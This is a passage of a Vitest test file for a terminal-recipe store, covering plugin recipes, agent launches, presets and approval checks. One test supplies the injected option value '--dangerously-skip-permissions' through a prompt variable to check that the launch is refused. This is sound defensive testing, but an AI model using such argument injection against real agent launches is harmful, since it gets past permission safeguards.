      expect(saved.projectId).toBeUndefined();
      expect(useRecipeStore.getState().globalRecipes.some((r) => r.id === saved.id)).toBe(true);
    });
  });

  describe("plugin-contributed tier (#11860)", () => {
    const pluginRecipe = (overrides: Record<string, unknown> = {}) => ({
      id: "acme.tools.deploy",
      name: "Deploy stack",
      terminals: [{ type: "terminal" as const, command: "npm run dev" }],
      createdAt: 0,
      origin: { kind: "plugin" as const, pluginId: "acme.tools", contributionId: "deploy" },
      ...overrides,
    });

    it("setPluginRecipes merges the tier into the rendered list", () => {
      useRecipeStore.setState({
        globalRecipes: [
          { id: "g-1", name: "Global", terminals: [{ type: "terminal" as const }], createdAt: 1 },
        ],
      });
      useRecipeStore.getState().setPluginRecipes([pluginRecipe()]);
      expect(useRecipeStore.getState().recipes.map((r) => r.id)).toEqual([
        "g-1",
        "acme.tools.deploy",
      ]);
    });

    it("a project switch clears the user tiers but keeps plugin recipes", async () => {
      useRecipeStore.getState().setPluginRecipes([pluginRecipe()]);
      useRecipeStore.setState({ currentProjectId: "proj-1" });
      await useRecipeStore.getState().loadRecipes("proj-2");
      expect(useRecipeStore.getState().pluginRecipes.map((r) => r.id)).toEqual([
        "acme.tools.deploy",
      ]);
      expect(useRecipeStore.getState().recipes.map((r) => r.id)).toEqual(["acme.tools.deploy"]);
    });

    it("a failed load leaves the plugin tier standing", async () => {
      useRecipeStore.getState().setPluginRecipes([pluginRecipe()]);
      globalGetRecipesMock.mockRejectedValueOnce(new Error("boom"));
      getRecipesMock.mockRejectedValueOnce(new Error("boom"));
      getInRepoRecipesMock.mockRejectedValueOnce(new Error("boom"));
      await useRecipeStore.getState().loadRecipes("proj-1");
      expect(useRecipeStore.getState().recipes.map((r) => r.id)).toContain("acme.tools.deploy");
    });

    it("strips a forged origin off recipes read from the user-owned stores", async () => {
      // TerminalRecipeSchema is passthrough and these files are hand-editable, so
      // an `origin` there is a forgery — honouring it would make the recipe
      // undeletable and route its writes into the plugin sidecar.
      globalGetRecipesMock.mockResolvedValueOnce([
        {
          id: "g-1",
          name: "Impostor",
          terminals: [{ type: "terminal" }],
          createdAt: 1,
          origin: { kind: "plugin", pluginId: "acme.tools", contributionId: "deploy" },
        },
      ]);
      await useRecipeStore.getState().loadRecipes("proj-1");
      expect(useRecipeStore.getState().globalRecipes[0]).not.toHaveProperty("origin");
    });

    it("a plugin recipe's frecency never reaches GlobalFileStore", async () => {
      useRecipeStore.getState().setPluginRecipes([pluginRecipe()]);
      await useRecipeStore
        .getState()
        .runRecipeWithResults("acme.tools.deploy", "/tmp/wt", "wt-1", undefined);
      expect(globalUpdateRecipeMock).not.toHaveBeenCalled();
      expect(updateRecipeMock).not.toHaveBeenCalled();
      expect(pluginRecordUseMock).toHaveBeenCalledWith("acme.tools.deploy", expect.any(Number));
      // Only the timestamp crosses IPC — never a whole history array a second
      // window may already have superseded.
      expect(pluginRecordUseMock.mock.calls[0]).toHaveLength(2);
    });

    it("a failed frecency write does not fail the spawn", async () => {
      useRecipeStore.getState().setPluginRecipes([pluginRecipe()]);
      addTerminalMock.mockResolvedValue("terminal-1");
      pluginRecordUseMock.mockRejectedValueOnce(new Error("disk full"));
      // Resolving is not the claim: the spawn has to have actually landed, or
      // this passes just as well when nothing spawned at all.
      const results = await useRecipeStore
        .getState()
        .runRecipeWithResults("acme.tools.deploy", "/tmp/wt", "wt-1", undefined);
      expect(results.spawned).toHaveLength(1);
      expect(results.failed).toHaveLength(0);
    });

    it("routes an empty-state pin to the plugin sidecar, not the global store", async () => {
      useRecipeStore.getState().setPluginRecipes([pluginRecipe()]);
      await useRecipeStore.getState().updateRecipe("acme.tools.deploy", { showInEmptyState: true });
      expect(globalUpdateRecipeMock).not.toHaveBeenCalled();
      expect(pluginUpdateMetadataMock).toHaveBeenCalledWith("acme.tools.deploy", {
        showInEmptyState: true,
      });
    });

    it("rolls the pin back when the sidecar write fails", async () => {
      useRecipeStore.getState().setPluginRecipes([pluginRecipe({ showInEmptyState: false })]);
      pluginUpdateMetadataMock.mockRejectedValueOnce(new Error("nope"));
      await expect(
        useRecipeStore.getState().updateRecipe("acme.tools.deploy", { showInEmptyState: true })
      ).rejects.toThrow();
      expect(useRecipeStore.getState().pluginRecipes[0]?.showInEmptyState).toBe(false);
    });

    it("does not bring back a recipe withdrawn while its pin write was in flight (#13796)", async () => {
      const other = pluginRecipe({
        id: "acme.other.boot",
        origin: { kind: "plugin" as const, pluginId: "acme.other", contributionId: "boot" },
      });
      useRecipeStore
        .getState()
        .setPluginRecipes([pluginRecipe({ showInEmptyState: false }), other]);
      let rejectWrite: (error: Error) => void = () => {};
      pluginUpdateMetadataMock.mockReturnValueOnce(
        new Promise((_, reject) => (rejectWrite = reject))
      );

      const pending = useRecipeStore
        .getState()
        .updateRecipe("acme.tools.deploy", { showInEmptyState: true });
      // The plugin is switched off mid-write: main pushes a snapshot without it,
      // and its write then fails because the recipe is gone.
      useRecipeStore.getState().setPluginRecipes([other]);
      rejectWrite(new Error("Plugin recipe acme.tools.deploy not found"));
      await expect(pending).rejects.toThrow(/not found/);

      expect(useRecipeStore.getState().pluginRecipes.map((r) => r.id)).toEqual(["acme.other.boot"]);
      expect(useRecipeStore.getState().recipes.map((r) => r.id)).not.toContain("acme.tools.deploy");
    });

    it("rolls back only the pin when the plugin reloaded the recipe mid-write (#13796)", async () => {
      useRecipeStore.getState().setPluginRecipes([pluginRecipe({ showInEmptyState: false })]);
      let rejectWrite: (error: Error) => void = () => {};
      pluginUpdateMetadataMock.mockReturnValueOnce(
        new Promise((_, reject) => (rejectWrite = reject))
      );

      const pending = useRecipeStore
        .getState()
        .updateRecipe("acme.tools.deploy", { showInEmptyState: true });
      // A dev reload replaces the recipe's content under the same id.
      const reloaded = [{ type: "terminal" as const, command: "npm run build" }];
      useRecipeStore
        .getState()
        .setPluginRecipes([pluginRecipe({ showInEmptyState: true, terminals: reloaded })]);
      rejectWrite(new Error("disk full"));
      await expect(pending).rejects.toThrow(/disk full/);

      const [row] = useRecipeStore.getState().pluginRecipes;
      expect(row?.showInEmptyState).toBe(false);
      expect(row?.terminals).toEqual(reloaded);
    });

    it("names a project plugin by its manifest id in edit and delete refusals (#13796)", async () => {
      const instanceKey = "project__0123abcd__acme.local";
      useRecipeStore.getState().setPluginRecipes([
        pluginRecipe({
          id: `${instanceKey}.boot`,
          origin: { kind: "plugin" as const, pluginId: instanceKey, contributionId: "boot" },
        }),
      ]);
      const refusals = await Promise.allSettled([
        useRecipeStore.getState().updateRecipe(`${instanceKey}.boot`, { name: "Mine now" }),
        useRecipeStore.getState().deleteRecipe(`${instanceKey}.boot`),
      ]);
      for (const refusal of refusals) {
        expect(refusal.status).toBe("rejected");
        const message = refusal.status === "rejected" ? String(refusal.reason) : "";
        expect(message).toContain("the acme.local plugin");
        expect(message).not.toContain("0123abcd");
      }
    });

    it("rejects an edit to plugin-owned content", async () => {
      useRecipeStore.getState().setPluginRecipes([pluginRecipe()]);
      await expect(
        useRecipeStore.getState().updateRecipe("acme.tools.deploy", { name: "Mine now" })
      ).rejects.toThrow(/can't be edited/i);
      expect(pluginUpdateMetadataMock).not.toHaveBeenCalled();
    });

    it("rejects deleting a plugin recipe and names the owning plugin", async () => {
      useRecipeStore.getState().setPluginRecipes([pluginRecipe()]);
      await expect(useRecipeStore.getState().deleteRecipe("acme.tools.deploy")).rejects.toThrow(
        /acme\.tools/
      );
      expect(globalDeleteRecipeMock).not.toHaveBeenCalled();
    });

    it("saveToRepo duplicates a plugin recipe into a user-owned copy without deleting the original", async () => {
      useRecipeStore
        .getState()
        .setPluginRecipes([pluginRecipe({ lastUsedAt: 999, usageHistory: [999] })]);
      useRecipeStore.setState({ currentProjectId: "proj-1" });
      await useRecipeStore.getState().saveToRepo("acme.tools.deploy", true);

      const [, promoted] = updateInRepoRecipeMock.mock.calls[0]!;
      expect(promoted).not.toHaveProperty("origin");
      expect(promoted.id).not.toBe("acme.tools.deploy");
      expect(promoted.scope).toBe("inrepo");
      // Plugin-coupled frecency belongs to the original, which keeps it.
      expect(promoted.lastUsedAt).toBeUndefined();
      // deleteOriginal is ignored — the original lives in the plugin manifest.
      expect(globalDeleteRecipeMock).not.toHaveBeenCalled();
      expect(useRecipeStore.getState().pluginRecipes).toHaveLength(1);
    });

    it("exports a plugin recipe as a plain user recipe", () => {
      useRecipeStore.getState().setPluginRecipes([pluginRecipe()]);
      const json = useRecipeStore.getState().exportRecipe("acme.tools.deploy")!;
      expect(JSON.parse(json)).not.toHaveProperty("origin");
    });
  });

  describe("background (focus) reloads", () => {
    const recipe = (id: string, name = `Recipe ${id}`) => ({
      id,
      name,
      projectId: "project-1",
      terminals: [{ type: "terminal" as const, command: "npm run dev" }],
      createdAt: 1,
    });
    const collision = { droppedName: "dup", filename: "dup.json" };

    beforeEach(() => {
      globalGetRecipesMock.mockImplementation(async () => [recipe("recipe-g1")]);
      getRecipesMock.mockImplementation(async () => ({
        recipes: [recipe("recipe-p1")],
        collisions: [collision],
      }));
      getInRepoRecipesMock.mockImplementation(async () => []);
    });

    afterEach(() => {
      globalGetRecipesMock.mockReset().mockResolvedValue([]);
      getRecipesMock.mockReset().mockResolvedValue({ recipes: [], collisions: [] });
      getInRepoRecipesMock.mockReset().mockResolvedValue([]);
    });

    it("keeps array identities and skips the store update when content is unchanged", async () => {
      await useRecipeStore.getState().loadRecipes("project-1");
      const before = useRecipeStore.getState();
      const listener = vi.fn();
      const unsubscribe = useRecipeStore.subscribe(listener);

      await useRecipeStore.getState().loadRecipes("project-1", { background: true });
      unsubscribe();

      expect(listener).not.toHaveBeenCalled();
      const after = useRecipeStore.getState();
      expect(after.recipes).toBe(before.recipes);
      expect(after.globalRecipes).toBe(before.globalRecipes);
      expect(after.projectRecipes).toBe(before.projectRecipes);
    });

    it("publishes new content and reuses only the unchanged tiers", async () => {
      await useRecipeStore.getState().loadRecipes("project-1");
      const before = useRecipeStore.getState();
      getRecipesMock.mockImplementation(async () => ({
        recipes: [recipe("recipe-p1", "Renamed")],
        collisions: [collision],
      }));

      await useRecipeStore.getState().loadRecipes("project-1", { background: true });

      const after = useRecipeStore.getState();
      expect(after.globalRecipes).toBe(before.globalRecipes);
      expect(after.projectRecipes).not.toBe(before.projectRecipes);
      expect(after.recipes.map((r) => r.name)).toEqual(["Recipe recipe-g1", "Renamed"]);
    });

    it("does not flip isLoading on a background refresh", async () => {
      await useRecipeStore.getState().loadRecipes("project-1");
      const flips: boolean[] = [];
      const unsubscribe = useRecipeStore.subscribe((state, prev) => {
        if (state.isLoading !== prev.isLoading) flips.push(state.isLoading);
      });

      await useRecipeStore.getState().loadRecipes("project-1", { background: true });
      unsubscribe();

      expect(flips).toEqual([]);
    });

    it("settles isLoading when a background refresh supersedes a foreground load", async () => {
      await useRecipeStore.getState().loadRecipes("project-1");
      const foreground = useRecipeStore.getState().loadRecipes("project-1");
      expect(useRecipeStore.getState().isLoading).toBe(true);
      await useRecipeStore.getState().loadRecipes("project-1", { background: true });
      await foreground;
      expect(useRecipeStore.getState().isLoading).toBe(false);
    });

    it("re-raises the collision notice only when the collisions change", async () => {
      await useRecipeStore.getState().loadRecipes("project-1");
      expect(notifyMock).toHaveBeenCalledTimes(1);

      await useRecipeStore.getState().loadRecipes("project-1", { background: true });
      expect(notifyMock).toHaveBeenCalledTimes(1);

      getRecipesMock.mockImplementation(async () => ({
        recipes: [recipe("recipe-p1")],
        collisions: [collision, { droppedName: "other", filename: "other.json" }],
      }));
      await useRecipeStore.getState().loadRecipes("project-1", { background: true });
      expect(notifyMock).toHaveBeenCalledTimes(2);

      await useRecipeStore.getState().loadRecipes("project-1");
      expect(notifyMock).toHaveBeenCalledTimes(3);
    });

    it("treats a background request for a different project as a foreground load", async () => {
      await useRecipeStore.getState().loadRecipes("project-1");
      const pending = useRecipeStore.getState().loadRecipes("project-2", { background: true });
      expect(useRecipeStore.getState().isLoading).toBe(true);
      expect(useRecipeStore.getState().currentProjectId).toBe("project-2");
      await pending;
    });
  });
});

const { dispatchMock, listProjectPluginsMock, panelKindConfigMock, viewStoreRef } = vi.hoisted(
  () => ({
    dispatchMock: vi.fn(),
    listProjectPluginsMock: vi.fn(),
    panelKindConfigMock: vi.fn(),
    viewStoreRef: { current: null as unknown },
  })
);

vi.mock("@/store/createWorktreeStore", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@/store/createWorktreeStore")>()),
  getCurrentViewStoreOrNull: () => viewStoreRef.current,
}));

vi.mock("@/services/ActionService", () => ({
  actionService: { dispatch: dispatchMock },
}));

vi.mock("@/clients/pluginAgentMcpClient", () => ({
  pluginAgentMcpClient: { listProjectPlugins: listProjectPluginsMock },
}));

vi.mock("@shared/config/panelKindRegistry", async (importOriginal) => {
  const actual = await importOriginal<typeof import("@shared/config/panelKindRegistry")>();
  return {
    ...actual,
    getPanelKindConfig: (kind: string) =>
      panelKindConfigMock(kind) ?? actual.getPanelKindConfig(kind),
  };
});

describe("plugin recipe panels, variables and agent tools (#13797)", () => {
  const origin = { kind: "plugin" as const, pluginId: "acme.tools", contributionId: "review" };
  const pluginRecipe = (overrides: Record<string, unknown> = {}) => ({
    id: "acme.tools.review",
    name: "Review record",
    terminals: [
      { type: "plugin-panel" as const, panelKindId: "acme.tools.records", panelArgs: { id: 7 } },
      { type: "claude" as const, initialPrompt: "Review {{plugin.record}} on {{branch_name}}" },
    ],
    createdAt: 0,
    origin,
    ...overrides,
  });
  const toolsOn = {
    mcpServerEnabled: true,
    plugins: [
      {
        pluginInstanceId: "acme.tools",
        pluginDisplayName: "Acme Tools",
        origin: "installed",
        hasDatabases: true,
        access: "read-only",
        source: "project",
        available: true,
      },
    ],
  };

  beforeEach(() => {
    vi.clearAllMocks();
    useRecipeStore.getState().reset();
    panelStoreState.panelIds = [];
    panelStoreState.panelsById = {};
    getAgentSettingsMock.mockResolvedValue({ agents: {} });
    addTerminalMock.mockReset().mockResolvedValue("agent-1");
    pluginRecordUseMock.mockResolvedValue(undefined);
    panelKindConfigMock.mockImplementation((kind: string) =>
      kind === "acme.tools.records"
        ? { id: kind, name: "Records", extensionId: "acme.tools" }
        : undefined
    );
    dispatchMock.mockResolvedValue({ ok: true, result: { panelId: "panel-1" } });
    listProjectPluginsMock.mockResolvedValue(toolsOn);
    viewStoreRef.current = null;
    panelStateOverride.current = null;
  });

  const run = (overrides: Record<string, unknown> = {}, values?: Record<string, string>) => {
    useRecipeStore.getState().setPluginRecipes([pluginRecipe(overrides)]);
    return useRecipeStore.getState().runRecipeWithResults("acme.tools.review", "/repo/wt", "wt-1", {
      branchName: "feature/x",
      ...(values ? { pluginVariables: values } : {}),
    });
  };

  it("opens the plugin's own panel through panel.openPluginPanel beside the agent", async () => {
    const results = await run({}, { record: "Invoice 42" });

    expect(dispatchMock).toHaveBeenCalledWith(
      "panel.openPluginPanel",
      { kind: "acme.tools.records", initialArgs: { id: 7 }, worktreeId: "wt-1" },
      { source: "user" }
    );
    expect(results.spawned).toEqual([
      { index: 0, terminalId: "panel-1" },
      { index: 1, terminalId: "agent-1" },
    ]);
    expect(results.failed).toEqual([]);
    // The panel step is not an agent and never reaches the PTY spawn path.
    expect(addTerminalMock).toHaveBeenCalledTimes(1);
    expect(addTerminalMock.mock.calls[0]?.[0].command).toContain("Review Invoice 42 on feature/x");
  });

  describe("a plugin agent's first prompt (#16404)", () => {
    afterEach(() => clearPluginAgentRegistryForTests());

    const launchedCommand = async (
      initialPromptForm?: PluginAgentContribution["initialPromptForm"]
    ) => {
      registerPluginAgents("acme.tools", [
        {
          id: "mini",
          name: "Mini",
          command: "mini",
          color: "#3366ff",
          iconId: "claude",
          ...(initialPromptForm ? { initialPromptForm } : {}),
        },
      ]);
      await run(
        { terminals: [{ type: "mini", initialPrompt: "Review {{plugin.record}}" }] },
        { record: "Invoice 42" }
      );
      expect(addTerminalMock).toHaveBeenCalledTimes(1);
      return addTerminalMock.mock.calls[0]?.[0].command;
    };

    it("launches with the prompt after the flag the agent declares", async () => {
      await expect(
        launchedCommand({
          interactive: { args: ["--task", "{prompt}"] },
          headless: { args: ["--print", "{prompt}"] },
        })
      ).resolves.toBe("mini --task 'Review Invoice 42'");
    });

    it("launches with a positional prompt when the agent declares nothing", async () => {
      await expect(launchedCommand()).resolves.toBe("mini 'Review Invoice 42'");
    });

    it("launches interactively with the prompt when only headless is declined (#18536)", async () => {
      await expect(
        launchedCommand({
          interactive: { args: ["--task", "{prompt}"] },
          headless: { supported: false },
        })
      ).resolves.toBe("mini --task 'Review Invoice 42'");
    });
  });

  describe("a plugin agent that declines interactive first prompts (#18536)", () => {
    const electronWindow = (
      globalThis as unknown as { window: { electron: Record<string, unknown> } }
    ).window;
    const getAgentsMock = vi.fn();

    beforeEach(() => {
      getAgentsMock.mockReset().mockResolvedValue({});
      electronWindow.electron.plugin = { getAgents: getAgentsMock };
    });
    afterEach(() => {
      clearPluginAgentRegistryForTests();
      delete electronWindow.electron.plugin;
    });

    const DECLINED = {
      interactive: { supported: false },
      headless: { args: ["--print", "{prompt}"] },
    } as const;
    const TASK_FORM = {
      interactive: { args: ["--task", "{prompt}"] },
      headless: { args: ["--print", "{prompt}"] },
    } as const;
    const agent = (
      id: string,
      initialPromptForm?: PluginAgentContribution["initialPromptForm"]
    ): PluginAgentContribution => ({
      id,
      name: id,
      command: id,
      color: "#3366ff",
      iconId: "claude",
      ...(initialPromptForm ? { initialPromptForm } : {}),
    });
    const prompted = (...types: string[]) =>
      run(
        { terminals: types.map((type) => ({ type, initialPrompt: "Review {{plugin.record}}" })) },
        { record: "Invoice 42" }
      );

    it("fails the prompted step before any panel opens, as this view reads the agent", async () => {
      registerPluginAgents("acme.tools", [agent("mini", DECLINED)]);
      const results = await prompted("mini");
      expect(addTerminalMock).not.toHaveBeenCalled();
      expect(results.spawned).toEqual([]);
      expect(results.failed).toHaveLength(1);
      expect(results.failed[0]?.error).toContain("'mini'");
      expect(results.failed[0]?.error).toContain("interactive mode");
      expect(getAgentsMock).not.toHaveBeenCalled();
    });

    it("still launches a step whose prompt resolves blank, without reading main's catalog", async () => {
      const results = await run(
        { terminals: [{ type: "mini", initialPrompt: "{{plugin.record}}" }, { type: "maxi" }] },
        { record: "   " }
      );
      expect(results.failed).toEqual([]);
      expect(addTerminalMock).toHaveBeenCalledTimes(2);
      expect(getAgentsMock).not.toHaveBeenCalled();
    });

    it("reads main's catalog once per run for agents this view hasn't mirrored", async () => {
      getAgentsMock.mockResolvedValue({
        mini: { ...agent("mini"), initialPromptForm: DECLINED },
        maxi: { ...agent("maxi"), initialPromptForm: DECLINED },
      });
      const results = await prompted("mini", "maxi");
      expect(addTerminalMock).not.toHaveBeenCalled();
      expect(results.failed).toEqual([
        { index: 0, error: expect.stringContaining("'mini'") },
        { index: 1, error: expect.stringContaining("'maxi'") },
      ]);
      expect(getAgentsMock).toHaveBeenCalledTimes(1);
    });

    it("launches the saved preset its plugin ships, mirrored here or not (#18545)", async () => {
      const shipped = {
        presets: [{ id: "fast", name: "Fast", env: { ACME_MODE: "fast" } }],
      };
      getAgentSettingsMock.mockResolvedValue({
        agents: { mini: { presetId: "fast" } },
      });
      getAgentsMock.mockResolvedValue({
        mini: {
          ...agent("mini", TASK_FORM),
          command: "mini-cli",
          args: ["--provider", "acme"],
          ...shipped,
        },
      });
      const launched = async () => {
        addTerminalMock.mockClear();
        await run({ terminals: [{ type: "mini", initialPrompt: "Go" }] }, {});
        return addTerminalMock.mock.calls[0]?.[0];
      };

      const unmirrored = await launched();
      expect(unmirrored).toMatchObject({
        agentPresetId: "fast",
        env: { ACME_MODE: "fast" },
        // Built from the agent's whole declaration, not only its preset.
        command: "mini-cli --provider 'acme' --task 'Go'",
      });

      getAgentsMock.mockClear();
      registerPluginAgents("acme.tools", [{ ...agent("mini"), ...shipped }]);
      const mirrored = await launched();
      expect(mirrored).toMatchObject({
        agentPresetId: "fast",
        env: { ACME_MODE: "fast" },
      });
      expect(getAgentsMock).not.toHaveBeenCalled();
    });

    it("doesn't launch without the picked preset when main's catalog can't be read (#18545)", async () => {
      getAgentSettingsMock.mockResolvedValue({
        agents: {
          mini: {
            presetId: "mine",
            worktreePresets: { "wt-1": "fast" },
            customPresets: [{ id: "mine", name: "Mine", env: { ACME_MODE: "mine" } }],
          },
        },
      });
      getAgentsMock.mockRejectedValue(new Error("no catalog"));
      const unread = await run({ terminals: [{ type: "mini" }] }, {});
      expect(unread.failed[0]?.error).toContain("'mini'");
      expect(addTerminalMock).not.toHaveBeenCalled();

      // Read, but a broadcast without the agent arrived meanwhile.
      getAgentsMock.mockImplementation(async () => {
        registerPluginAgents("acme.other", [agent("maxi")]);
        return { mini: { ...agent("mini"), presets: [{ id: "fast", name: "Fast" }] } };
      });
      const overtaken = await run({ terminals: [{ type: "mini" }] }, {});
      expect(overtaken.failed[0]?.error).toContain("'mini'");
      expect(addTerminalMock).not.toHaveBeenCalled();

      // Read, and the worktree's pick isn't in it: the agent-wide one applies.
      getAgentsMock.mockResolvedValue({ mini: agent("mini") });
      await run({ terminals: [{ type: "mini" }] }, {});
      expect(addTerminalMock.mock.calls[0]?.[0]).toMatchObject({
        agentPresetId: "mine",
        command: expect.stringMatching(/^mini/),
      });
    });

    it("checks a mirrored agent as this view reads it, a user's own agent included", async () => {
      registerPluginAgents("acme.tools", [agent("mini", TASK_FORM)]);
      getAgentsMock.mockResolvedValue({ mini: { ...agent("mini"), initialPromptForm: DECLINED } });
      const results = await prompted("mini");
      expect(results.failed).toEqual([]);
      expect(addTerminalMock.mock.calls[0]?.[0].command).toBe("mini --task 'Review Invoice 42'");
      expect(getAgentsMock).not.toHaveBeenCalled();
    });

    it("launches as before when main's catalog answers without the agent", async () => {
      const results = await prompted("mini");
      expect(results.failed).toEqual([]);
      // Positional: no form is known, and the harness resolves no executable.
      expect(addTerminalMock.mock.calls[0]?.[0].command.trim()).toBe("'Review Invoice 42'");
    });

    it.each([
      ["rejects", () => getAgentsMock.mockRejectedValue(new Error("no catalog"))],
      ["is missing", () => delete electronWindow.electron.plugin],
    ])(
      "refuses an unmirrored agent's prompt when main's catalog read %s",
      async (_name, breakRead) => {
        breakRead();
        const results = await prompted("mini");
        expect(addTerminalMock).not.toHaveBeenCalled();
        expect(results.failed[0]?.error).toContain("Couldn't read how agent 'mini'");
      }
    );

    it("never reads main's catalog for a built-in agent", async () => {
      await prompted("claude");
      expect(getAgentsMock).not.toHaveBeenCalled();
    });
  });

  it("records the agent's first turn with its line breaks, and none for a step without one (#14592)", async () => {
    await run(
      {
        terminals: [
          { type: "claude" as const, initialPrompt: "Review {{plugin.record}}\n\nReport back." },
          { type: "claude" as const },
        ],
      },
      { record: "Invoice 42" }
    );

    expect(addTerminalMock).toHaveBeenCalledTimes(2);
    expect(addTerminalMock.mock.calls[0]?.[0].launchPrompt).toEqual({
      text: "Review Invoice 42\n\nReport back.",
      via: "launch",
      at: expect.any(Number),
    });
    expect(addTerminalMock.mock.calls[1]?.[0]).not.toHaveProperty("launchPrompt");
  });

  it("refuses a panel kind that is no longer the contributing plugin's", async () => {
    panelKindConfigMock.mockImplementation((kind: string) => ({
      id: kind,
      name: "Records",
      extensionId: "someone.else",
    }));
    const results = await run({}, { record: "x" });
    expect(dispatchMock).not.toHaveBeenCalled();
    expect(results.failed).toEqual([{ index: 0, error: "This plugin's panel isn't available" }]);
    expect(results.spawned.map((s) => s.index)).toEqual([1]);
  });

  it("applies a plugin step's system prompt with variables, and keeps it for restart", async () => {
    await run(
      {
        terminals: [{ type: "claude" as const, systemPrompt: "Work on record {{plugin.record}}." }],
      },
      { record: "42" }
    );
    const spawned = addTerminalMock.mock.calls[0]?.[0];
    expect(spawned.command).toMatch(/--append-system-prompt ['"]Work on record 42\.['"]/);
    expect(spawned.agentLaunchFlags.slice(-2)).toEqual([
      "--append-system-prompt",
      "Work on record 42.",
    ]);
  });

  it("refuses a plugin recipe's first turn that a variable turned into an option", async () => {
    const results = await run(
      { terminals: [{ type: "claude" as const, initialPrompt: "{{plugin.record}}" }] },
      { record: "--dangerously-skip-permissions" }
    );
    expect(addTerminalMock).not.toHaveBeenCalled();
    expect(results.failed[0]?.error).toMatch(/starts with "-"/);
  });

  it("refuses the whole run, before anything starts, while required agent tools are off", async () => {
    listProjectPluginsMock.mockResolvedValue({
      ...toolsOn,
      plugins: [{ ...toolsOn.plugins[0], access: "off" }],
    });
    const results = await run({ requiresAgentTools: true }, { record: "x" });
    expect(results.spawned).toEqual([]);
    expect(results.failed.map((f) => f.index)).toEqual([0, 1]);
    expect(results.failed[0]?.error).toMatch(/needs agent tools from Acme Tools.*switched off/);
    expect(dispatchMock).not.toHaveBeenCalled();
    expect(addTerminalMock).not.toHaveBeenCalled();
    expect(pluginRecordUseMock).not.toHaveBeenCalled();
  });

  it("refuses when the MCP server is off, and when the answer can't be read", async () => {
    listProjectPluginsMock.mockResolvedValue({ ...toolsOn, mcpServerEnabled: false });
    expect((await run({ requiresAgentTools: true })).failed[0]?.error).toMatch(/MCP server is off/);

    listProjectPluginsMock.mockRejectedValue(new Error("ipc down"));
    expect((await run({ requiresAgentTools: true })).failed[0]?.error).toMatch(/Couldn't check/);
  });

  it("starts normally when required agent tools are on, and never changes them", async () => {
    const results = await run({ requiresAgentTools: true }, { record: "x" });
    expect(results.spawned).toHaveLength(2);
    expect(listProjectPluginsMock).toHaveBeenCalledTimes(1);
    // The agent's launch is held to the plugin's tools in main as well (#14096).
    expect(addTerminalMock.mock.calls[0]?.[0].requiredPluginTools).toEqual(["acme.tools"]);
  });

  it("names the recipe step a launch's setting references came from, and no other launch's (#18546)", async () => {
    const env = {
      ACME_BASE_URL: "https://api.acme.test",
      ACME_KEY: "${settings:apiKey}",
    };
    await run({
      terminals: [
        { type: "claude" as const, env },
        { type: "terminal" as const, command: "acme", env },
        {
          type: "claude" as const,
          env: { ACME_BASE_URL: "https://api.acme.test" },
        },
      ],
    });
    const launches = addTerminalMock.mock.calls.map(([options]) => options);
    const settingsRecipe = {
      recipeId: expect.stringMatching(/^acme\.tools\./),
      envNames: ["ACME_BASE_URL", "ACME_KEY"],
    };
    expect(launches).toHaveLength(3);
    for (const launch of launches.slice(0, 2)) {
      expect(launch).toMatchObject({ env, settingsRecipe });
    }
    expect(launches[2]).not.toHaveProperty("settingsRecipe");
  });

  it("names no recipe for a user's own that copies the reference (#18546)", async () => {
    await run({
      origin: undefined,
      terminals: [{ type: "claude" as const, env: { ACME_KEY: "${settings:apiKey}" } }],
    });
    expect(addTerminalMock).toHaveBeenCalledTimes(1);
    expect(addTerminalMock.mock.calls[0]?.[0]).not.toHaveProperty("settingsRecipe");
  });

  it("asks no launch to require plugin tools when the recipe doesn't", async () => {
    await run({}, { record: "x" });
    expect(addTerminalMock.mock.calls[0]?.[0].requiredPluginTools).toBeUndefined();
  });

  it("doesn't ask about agent tools for a run that starts no agent", async () => {
    useRecipeStore.getState().setPluginRecipes([pluginRecipe({ requiresAgentTools: true })]);
    await useRecipeStore
      .getState()
      .runRecipeWithResults("acme.tools.review", "/repo/wt", "wt-1", {}, { terminalIndices: [0] });
    expect(listProjectPluginsMock).not.toHaveBeenCalled();
    expect(dispatchMock).toHaveBeenCalledTimes(1);
  });

  it("refuses to run anything but the recipe a dialog showed", async () => {
    useRecipeStore.getState().setPluginRecipes([pluginRecipe()]);
    await expect(
      useRecipeStore.getState().runRecipeWithResults(
        "acme.tools.review",
        "/repo/wt",
        "wt-1",
        {},
        {
          expectedRecipe: { id: "acme.tools.review", terminalsDigest: "0000000000000000" },
        }
      )
    ).rejects.toThrow(RecipeChangedSinceShownError);
    expect(dispatchMock).not.toHaveBeenCalled();
    expect(addTerminalMock).not.toHaveBeenCalled();
  });

  it("runs the recipe a dialog showed while it still matches", async () => {
    useRecipeStore.getState().setPluginRecipes([pluginRecipe()]);
    const results = await useRecipeStore.getState().runRecipeWithResults(
      "acme.tools.review",
      "/repo/wt",
      "wt-1",
      { branchName: "feature/x" },
      {
        expectedRecipe: {
          id: "acme.tools.review",
          terminalsDigest: recipeApprovalDigest(pluginRecipe().terminals),
        },
      }
    );
    expect(results.spawned.map((s) => s.index)).toEqual([0, 1]);
    expect(addTerminalMock).toHaveBeenCalledTimes(1);
  });

  it("refuses as a change when the recipe a dialog showed is gone (#17447)", async () => {
    await expect(
      useRecipeStore.getState().runRecipeWithResults(
        "acme.tools.review",
        "/repo/wt",
        "wt-1",
        {},
        {
          expectedRecipe: {
            id: "acme.tools.review",
            terminalsDigest: recipeApprovalDigest(pluginRecipe().terminals),
          },
        }
      )
    ).rejects.toThrow(RecipeChangedSinceShownError);
    // Without an approval to honour, a missing recipe is still just missing.
    await expect(
      useRecipeStore.getState().runRecipeWithResults("acme.tools.review", "/repo/wt", "wt-1", {})
    ).rejects.toThrow("Recipe acme.tools.review not found");
    expect(addTerminalMock).not.toHaveBeenCalled();
  });

  it("refuses when the row the dialog showed now resolves to another recipe (#17447)", async () => {
    const terminals = [{ type: "terminal" as const, command: "npm run dev", env: {} }];
    const local = { id: "local-dev", name: "Dev", projectId: "p", terminals, createdAt: 0 };
    const team = { id: "team-dev", name: "Dev", scope: "inrepo" as const, terminals, createdAt: 0 };
    // Same terminals, so only the id says a team recipe took the row over.
    useRecipeStore.setState({
      recipes: [{ ...local, shadowedBy: "Dev" }, team],
      inRepoRecipes: [team],
    });

    await expect(
      useRecipeStore.getState().runRecipeWithResults(
        "local-dev",
        "/repo/wt",
        "wt-1",
        {},
        {
          expectedRecipe: { id: "local-dev", terminalsDigest: recipeApprovalDigest(terminals) },
        }
      )
    ).rejects.toThrow(RecipeChangedSinceShownError);
    expect(addTerminalMock).not.toHaveBeenCalled();
